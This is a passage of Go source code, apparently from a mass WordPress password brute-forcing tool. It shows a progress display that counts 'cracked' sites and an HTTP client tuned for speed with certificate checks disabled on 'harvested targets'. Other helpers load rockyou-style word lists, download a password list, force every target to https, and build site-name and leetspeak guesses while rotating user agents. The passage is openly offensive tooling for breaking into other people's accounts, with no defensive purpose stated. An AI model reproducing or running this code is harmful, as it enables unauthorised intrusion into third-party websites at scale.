	if !*verbose || !term.IsTerminal(int(os.Stderr.Fd())) {
		<-workerStop
		return
	}
	t := time.NewTicker(500 * time.Millisecond)
	defer t.Stop()
	for {
		select {
		case <-workerStop:
			return
		case <-t.C:
			elapsed := time.Since(startTime).Seconds()
			fmt.Fprintf(os.Stderr, "\r\033[K[%d/%d sites] w:%d/%d q:%d | ✓%d ⊘%d | %.0f/s",
				stats.completed.Load(), total,
				liveWorkers.Load(), targetWorkers.Load(),
				len(attemptQueue),
				stats.cracked.Load(), stats.skipped.Load(),
				float64(stats.requests.Load())/elapsed)
		}
	}
}

// ============================================================================
// UTILITIES
// ============================================================================

func newHTTPClient() *fasthttp.Client {
	connsPerHost := max(*maxWorkers/max(*maxActive, 1)*2, 64)
	c := &fasthttp.Client{
		ReadTimeout:                   time.Duration(*timeoutSec) * time.Second,
		WriteTimeout:                  time.Duration(*timeoutSec) * time.Second,
		MaxConnsPerHost:               connsPerHost,
		MaxIdleConnDuration:           60 * time.Second,
		MaxConnWaitTimeout:            10 * time.Second,
		MaxResponseBodySize:           2 << 20,
		NoDefaultUserAgentHeader:      true,
		DisableHeaderNamesNormalizing: true,
		Dial:                          cachedDial,
		// A shared ticket cache makes reconnects to the same host resume
		// instead of doing a full handshake, which is otherwise the largest
		// CPU cost per attempt. Verification is off by default because broken
		// certificate chains are common on harvested targets.
		TLSConfig: &tls.Config{
			InsecureSkipVerify: !*verifyTLS,
			ClientSessionCache: tls.NewLRUClientSessionCache(4096),
		},
	}
	return c
}

// readWords loads a word list (one word per line). Blank lines and #comments
// are skipped, and stray whitespace is split so exported rockyou-style lists
// work too.
func readWords(path string) ([]string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var words []string
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		words = append(words, strings.Fields(line)...)
	}
	return words, nil
}

func readLines(path string) ([]string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var lines []string
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line != "" && !strings.HasPrefix(line, "#") {
			lines = append(lines, line)
		}
	}
	return lines, nil
}

func downloadPassFile(filename string) error {
	url := "https://raw.githubusercontent.com/rel7z/wp-bruter/main/pass.txt"
	req := fasthttp.AcquireRequest()
	defer fasthttp.ReleaseRequest(req)
	req.SetRequestURI(url)

	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseResponse(resp)

	client := &fasthttp.Client{
		ReadTimeout:  10 * time.Second,
		WriteTimeout: 10 * time.Second,
	}

	if err := client.Do(req, resp); err != nil {
		return fmt.Errorf("download failed: %w", err)
	}

	if resp.StatusCode() != 200 {
		return fmt.Errorf("HTTP %d", resp.StatusCode())
	}

	return os.WriteFile(filename, resp.Body(), 0o644)
}

// normalizeSite forces https. A harvested list is full of http:// leftovers
// and most of those immediately redirect anyway, so everything is attacked on
// https; a host that only speaks http is simply dropped at pre-flight.
func normalizeSite(site string) string {
	site = strings.TrimSpace(site)
	if i := strings.Index(site, "://"); i >= 0 {
		site = site[i+3:]
	}
	return "https://" + strings.TrimRight(site, "/")
}

func dedupeSites(raw []string) []string {
	seen := make(map[string]bool, len(raw))
	out := make([]string, 0, len(raw))
	for _, s := range raw {
		n := normalizeSite(s)
		if !seen[n] {
			seen[n] = true
			out = append(out, n)
		}
	}
	return out
}

var multiPartTLDs = map[string]bool{
	"co.uk": true, "org.uk": true, "ac.uk": true, "gov.uk": true,
	"com.au": true, "net.au": true, "org.au": true,
	"co.id": true, "or.id": true, "ac.id": true,
	"com.br": true, "com.mx": true, "co.nz": true, "co.in": true,
	"com.tr": true, "com.sg": true, "com.my": true, "com.ph": true,
	"co.za": true, "com.co": true, "com.ar": true, "com.pl": true,
}

// extractSiteInfo returns the site's distinguishing label. IP targets have
// no domain label, so they return "".
func extractSiteInfo(siteURL string) (siteName, domainName string) {
	parsed, err := url.Parse(siteURL)
	if err != nil || parsed == nil {
		return "", ""
	}
	host := strings.TrimPrefix(parsed.Hostname(), "www.")
	if net.ParseIP(host) != nil {
		return "", ""
	}
	parts := strings.Split(host, ".")
	switch {
	case len(parts) >= 3 && multiPartTLDs[parts[len(parts)-2]+"."+parts[len(parts)-1]]:
		siteName = parts[len(parts)-3]
	case len(parts) >= 2:
		siteName = parts[len(parts)-2]
	default:
		siteName = parts[0]
	}
	return siteName, siteName
}

func randomUA() string {
	return userAgents[rand.Intn(len(userAgents))]
}

func toLeet(s string) string {
	return strings.NewReplacer(
		"a", "4", "A", "4", "e", "3", "E", "3",
		"i", "1", "I", "1", "o", "0", "O", "0",
		"s", "5", "S", "5", "t", "7", "T", "7",
	).Replace(s)
}

func capitalize(s string) string {
	if len(s) == 0 {
		return s
	}
	r, size := utf8.DecodeRuneInString(s)
	return strings.ToUpper(string(r)) + s[size:]
}

func truncate(s string, max int) string {
	if len(s) <= max {
		return s
	}
	return s[:max-3] + "..."
}
